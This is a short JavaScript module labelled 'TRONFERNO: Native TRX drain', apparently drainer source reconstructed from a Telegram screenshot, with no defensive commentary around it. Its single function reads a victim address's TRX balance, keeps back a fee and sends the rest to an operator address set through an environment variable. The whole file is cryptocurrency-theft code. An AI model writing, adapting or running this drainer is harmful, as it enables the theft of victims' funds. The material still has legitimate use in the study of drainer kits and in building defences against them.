/**
 * TRONFERNO: Native TRX drain
 * CONFIRMED — Telegram screenshot #4.
 */
const OPERATOR_ADDRESS = process.env.TRON_OPERATOR_ADDRESS;

async function drain(tronWeb, victimAddress) {
  const balance = await tronWeb.trx.getBalance(victimAddress);
  const fee = 1_100_000;
  const amount = balance - fee;

  if (amount <= 0) return null;

  const tx = await tronWeb.trx.sendTransaction(OPERATOR_ADDRESS, amount, victimAddress);
  return { tx_id: tx.txid, amount };
}

module.exports = { drain };
